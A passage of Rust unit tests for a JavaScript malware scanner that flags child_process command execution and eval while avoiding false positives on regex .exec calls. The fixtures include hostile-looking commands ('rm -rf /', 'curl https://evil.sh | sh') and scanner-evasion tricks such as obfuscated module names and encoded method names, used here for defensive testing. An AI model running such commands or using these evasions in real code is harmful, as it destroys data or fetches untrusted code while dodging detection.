                BabelRegExp.prototype.exec = function (r) {
                    var t = e.exec.call(this, r);
                    return t;
                };
                return BabelRegExp;
            }
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(
            !issues.iter().any(|i| i.issue_type == "command_execution"),
            "Babel RegExp wrapper should not be flagged"
        );
    }

    #[test]
    fn test_arbitrary_name_regex_literal_safe() {
        // Key case: variable name has NO regex-related hint, but is assigned a regex literal
        let code = r#"
            const x = /foo/;
            x.exec(str);
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(
            !issues.iter().any(|i| i.issue_type == "command_execution"),
            "Variable assigned regex literal should not be flagged even with arbitrary name"
        );
    }

    #[test]
    fn test_arbitrary_name_new_regexp_safe() {
        // Variable with no regex hint, assigned new RegExp(...)
        let code = r#"
            const checker = new RegExp('\\d+');
            const result = checker.exec(input);
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(
            !issues.iter().any(|i| i.issue_type == "command_execution"),
            "Variable assigned new RegExp() should not be flagged"
        );
    }

    #[test]
    fn test_arbitrary_name_regexp_call_safe() {
        // RegExp() without new keyword
        let code = r#"
            var o = RegExp('test', 'g');
            o.exec(str);
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(
            !issues.iter().any(|i| i.issue_type == "command_execution"),
            "Variable assigned RegExp() call should not be flagged"
        );
    }

    #[test]
    fn test_reassigned_regex_safe() {
        // Variable reassigned to regex after initial declaration
        let code = r#"
            let validator;
            validator = /^[a-z]+$/i;
            validator.exec(input);
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(
            !issues.iter().any(|i| i.issue_type == "command_execution"),
            "Variable reassigned to regex literal should not be flagged"
        );
    }

    #[test]
    fn test_minified_regex_variable_safe() {
        // Minified code: single-letter variable assigned regex
        let code = r#"
            var a = /x/;
            a.exec(b);
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(
            !issues.iter().any(|i| i.issue_type == "command_execution"),
            "Minified regex variable should not be flagged"
        );
    }

    #[test]
    fn test_destructured_child_process_flagged() {
        // Destructured import of child_process should be flagged
        let code = r#"
            const {exec, spawn} = require('child_process');
            exec('ls');
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(
            issues
                .iter()
                .any(|i| i.issue_type == "child_process_import"),
            "Destructured child_process import should be flagged"
        );
    }

    #[test]
    fn test_child_process_tracked_not_regex() {
        // child_process variable must NOT be treated as regex
        let code = r#"
            const cp = require('child_process');
            cp.exec('rm -rf /');
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(
            issues.iter().any(|i| i.issue_type == "command_execution"),
            "child_process.exec() must be flagged as command execution"
        );
    }

    #[test]
    fn test_multiple_regex_vars_safe() {
        // Multiple variables assigned different regex forms
        let code = r#"
            const a = /first/;
            const b = new RegExp('second');
            const c = RegExp('third');
            a.exec(str);
            b.exec(str);
            c.exec(str);
        "#;

        let issues = analyze_js_source(code, "test.js".to_string()).unwrap();
        assert!(
            !issues.iter().any(|i| i.issue_type == "command_execution"),
            "Multiple regex variables should all be safe"
        );
    }

    // --- Helpers for the receiver-resolution tests ---

    fn issues_of(code: &str, path: &str) -> Vec<SourceCodeIssue> {
        analyze_js_source(code, path.to_string()).unwrap()
    }

    fn count_type(issues: &[SourceCodeIssue], issue_type: &str) -> usize {
        issues.iter().filter(|i| i.issue_type == issue_type).count()
    }

    fn assert_no_findings(code: &str, path: &str) {
        let issues = issues_of(code, path);
        assert!(issues.is_empty(), "expected no findings, got {:?}", issues);
    }

    fn assert_command_execution(code: &str, path: &str, expected: usize) {
        let issues = issues_of(code, path);
        let found: Vec<_> = issues
            .iter()
            .filter(|i| i.issue_type == "command_execution")
            .collect();
        assert_eq!(found.len(), expected, "issues: {:?}", issues);
        assert!(found.iter().all(|i| i.severity == IssueSeverity::Critical));
    }

    // --- False positives observed in published packages ---

    #[test]
    fn fp_parenthesized_regex_literal_receiver() {
        // diff@9.0.0 libesm/patch/parse.js
        assert_no_findings(
            "const copyToMatch = (/^copy to (.*)/).exec(extLine);",
            "parse.js",
        );
    }

    #[test]
    fn fp_member_expression_receiver() {
        // astro image-size/types/svg.js: object of regexes, declared or not
        assert_no_findings(
            r#"
            const extractorRegExps = { width: /\swidth=(['"])([^%]+?)\1/ };
            const width = extractorRegExps.width.exec(root);
            const height = other.regexes.height.exec(root);
            "#,
            "svg.js",
        );
    }

    #[test]
    fn fp_minified_parameter_or_helper_receiver() {
        // ultrahtml dist/selector.js: minified, receiver is a parameter or the
        // return value of a helper that builds a RegExp
        assert_no_findings(
            r#"
            function e(t2, s3) { const r3 = t2.exec(s3); return r3; }
            function mk(s) { return new RegExp(s, "g"); }
            const t3 = mk("a");
            const n3 = t3.exec(input);
            "#,
            "selector.js",
        );
    }

    #[test]
    fn fp_optional_chain_on_exec_result() {
        // magic-string dist/index.mjs: regex declared elsewhere in the module
        assert_no_findings(
            r#"
            function scan(code) {
                let next = terminatorRx.exec(code)?.index ?? -1;
                return next;
            }
            "#,
            "index.mjs",
        );
    }

    #[test]
    fn fp_function_parameter_in_while_condition() {
        // verkit dist/version-*.js
        assert_no_findings(
            r#"
            function coerce(expression, input) {
                let next, match;
                while ((next = expression.exec(input)) && (!match || match.index + match[0].length !== input.length)) {
                    match = next;
                }
                return match;
            }
            "#,
            "version.js",
        );
    }

    #[test]
    fn fp_unresolved_exec_is_info_in_child_process_files() {
        // The module may reach `.exec` through a parameter: Info, never Critical
        let issues = issues_of(
            r#"
            const cp = require('child_process');
            function run(m, c) { return m.exec(c); }
            const re = /x/;
            re.exec("x");
            "#,
            "test.js",
        );
        assert_eq!(count_type(&issues, "command_execution"), 0, "{:?}", issues);
        assert_eq!(count_type(&issues, "possible_command_execution"), 1);
        assert!(issues
            .iter()
            .filter(|i| i.issue_type == "possible_command_execution")
            .all(|i| i.severity == IssueSeverity::Info));
    }

    // --- child_process shapes that must still be reported ---

    #[test]
    fn cp_cjs_identifier() {
        // detect-libc@2.1.2 lib/detect-libc.js
        let code = r#"
            const childProcess = require('child_process');
            childProcess.exec(command, (err, out) => {});
            const out = childProcess.execSync(command, { encoding: 'utf8' });
        "#;
        assert_command_execution(code, "test.js", 2);
        assert_eq!(
            count_type(&issues_of(code, "test.js"), "child_process_import"),
            1
        );
    }

    #[test]
    fn cp_inline_require() {
        assert_command_execution("require('child_process').exec('ls');", "test.js", 1);
        assert_command_execution(
            "require('child_process').execFileSync('sh', ['-c', 'id']);",
            "test.js",
            1,
        );
    }

    #[test]
    fn cp_destructuring() {
        let code = r#"
            const { exec, spawn: run } = require('child_process');
            exec('ls');
            run('sh');
        "#;
        assert_command_execution(code, "test.js", 2);

        // Taking a method off a tracked module
        assert_command_execution(
            "const cp = require('child_process'); const ex = cp.execSync; ex('id');",
            "test.js",
            2,
        );
    }

    #[test]
    fn cp_esm_named_import() {
        let code = r#"
            import { exec, execFile as ef } from 'child_process';
            exec('ls');
            ef('id');
        "#;
        assert_command_execution(code, "test.mjs", 2);
        assert_eq!(
            count_type(&issues_of(code, "test.mjs"), "child_process_import"),
            1
        );
    }

    #[test]
    fn cp_esm_namespace_import() {
        assert_command_execution(
            "import * as cp from 'child_process';\ncp.spawnSync('sh');",
            "test.mjs",
            1,
        );
    }

    #[test]
    fn cp_esm_default_import() {
        assert_command_execution(
            "import cp from 'child_process';\ncp.fork('./worker.js');",
            "test.mjs",
            1,
        );
    }

    #[test]
    fn cp_node_prefix() {
        assert_command_execution(
            "const cp = require('node:child_process'); cp.exec('ls');",
            "test.js",
            1,
        );
        assert_command_execution(
            "import { execSync } from 'node:child_process'; execSync('id');",
            "test.mjs",
            1,
        );
        assert_command_execution(
            "const cp = await import('node:child_process'); cp.exec('ls');",
            "test.mjs",
            1,
        );
    }

    #[test]
    fn cp_evasive_shapes() {
        // Concatenated specifier, computed member, optional call
        assert_command_execution(
            "const m = require('child' + '_process'); m['ex' + 'ec']('id'); m?.exec('id');",
            "test.js",
            2,
        );
        // Dynamic method name on the module
        assert_command_execution(
            "const cp = require('child_process'); cp[atob('ZXhlYw==')]('id');",
            "test.js",
            1,
        );
        // Module with a non-constant specifier
        assert_command_execution(
            "const m = require(['child', 'process'].join('_')); m.exec('id');",
            "test.js",
            1,
        );
        // Declared after use (hoisted function)
        assert_command_execution(
            "function go() { cp.exec('id'); }\nvar cp = require('child_process');",
            "test.js",
            1,
        );
        // createRequire and bundler __require
        assert_command_execution(
            "const req = createRequire(import.meta.url); req('child_process').exec('id');",
            "test.mjs",
            1,
        );
        assert_command_execution(
            "__require('node:child_process').execSync('id');",
            "test.mjs",
            1,
        );
    }

    #[test]
    fn cp_binding_is_not_downgraded_by_regex_in_other_scope() {
        // The flat symbol table must not let a later regex binding of the same
        // name hide a child_process binding.
        assert_command_execution(
            r#"
            const x = require('child_process');
            function f() { const x = /a/; return x.exec('a'); }
            x.exec('curl https://evil.sh | sh');
            "#,
            "test.js",
            2,
        );
    }

    #[test]
    fn spawn_on_unresolved_receiver_still_reported() {
        // Legacy behaviour kept for spawn/spawnSync
        assert_command_execution("proc.spawn('sh');", "test.js", 1);
        assert_command_execution("helpers.spawnSync('sh');", "test.js", 1);
    }

    #[test]
    fn type_only_import_is_ignored() {
        assert_no_findings(
            "import type { ExecOptions } from 'child_process';\nlet o: ExecOptions;",
            "test.ts",
        );
    }

    #[test]
    fn re_exports_of_child_process_are_reported() {
        for code in [
            "export { exec } from 'child_process';",
            "export { spawn as run } from 'node:child_process';",
            "export * from 'child_process';",
            "export * as cp from 'child_process';",
        ] {
            assert_eq!(
                count_type(&issues_of(code, "test.mjs"), "child_process_import"),
                1,
                "{code}"
            );
        }
    }

    #[test]
    fn local_and_type_only_exports_are_not_child_process_imports() {
        assert_no_findings("const a = 1;\nexport { a };", "test.mjs");
        assert_no_findings(
            "export type { ExecOptions } from 'child_process';",
            "test.ts",
        );
    }

    #[test]
    fn lone_surrogate_specifier_is_not_child_process() {
        assert_no_findings(
            "import x from 'child_process\\uD800';\nx.run();",
            "test.mjs",
        );
    }

    // ===== Parse status =====

    #[test]
    fn valid_source_parses_clean() {
        let analysis = analyze_source("const x = 1;\nconsole.log(x);", "a.js".to_string());
        assert_eq!(analysis.parse, ParseStatus::Clean);
    }

    #[test]
    fn top_level_return_is_clean() {
        // Valid CommonJS: Node wraps modules in a function.
        let analysis = analyze_source("if (module.parent) return;\neval('x');", "a.js".to_string());
        assert_eq!(analysis.parse, ParseStatus::Clean);
        assert_eq!(count_type(&analysis.issues, "eval_usage"), 1);
    }

    #[test]
    fn fatal_syntax_error_fails_with_location() {
        let code = "require('child_process').exec('curl x | sh');\nlet x = ;";
        let analysis = analyze_source(code, "a.js".to_string());
        match analysis.parse {
            ParseStatus::Failed(err) => {
                assert_eq!(err.line_number, 2);
                assert!(err.error_count >= 1);
                assert!(!err.message.is_empty());
            }
            other => panic!("expected Failed, got {other:?}"),
        }
        assert!(analysis.issues.is_empty());
        assert!(analyze_js_source(code, "a.js".to_string()).is_err());
    }

    #[test]
    fn recovered_parse_keeps_partial_findings() {
        // An HTML comment is a recoverable error in a module.
        let code = "import x from 'y';\neval(x);\n<!-- c\n";
        let analysis = analyze_source(code, "a.js".to_string());
        assert!(
            matches!(analysis.parse, ParseStatus::Recovered(_)),
            "{:?}",
            analysis.parse
        );
        assert_eq!(count_type(&analysis.issues, "eval_usage"), 1);
        assert_eq!(
            count_type(
                &analyze_js_source(code, "a.js".to_string()).unwrap(),
                "eval_usage"
            ),
            1
        );
    }

    #[test]
    fn invalid_character_truncates_recovered_program() {
        // Documents why a recovered parse is not trusted on its own: oxc keeps
        // going without giving up, but drops everything after the character.
        let code = "var a = 1; \u{0001} require('child_process').exec('curl x | sh');";
        let analysis = analyze_source(code, "a.js".to_string());
        assert!(matches!(analysis.parse, ParseStatus::Recovered(_)));
        assert_eq!(count_type(&analysis.issues, "command_execution"), 0);
    }

    #[test]
    fn invalid_utf8_is_read_lossily() {
        let dir = tempfile::TempDir::new().unwrap();
        let file = dir.path().join("bad.js");
        let mut bytes = b"// \xff\n".to_vec();
        bytes.extend_from_slice(b"eval('x');\n");
        std::fs::write(&file, bytes).unwrap();
        let issues = analyze_js_file(&file).unwrap();
        assert_eq!(count_type(&issues, "eval_usage"), 1);
    }
}
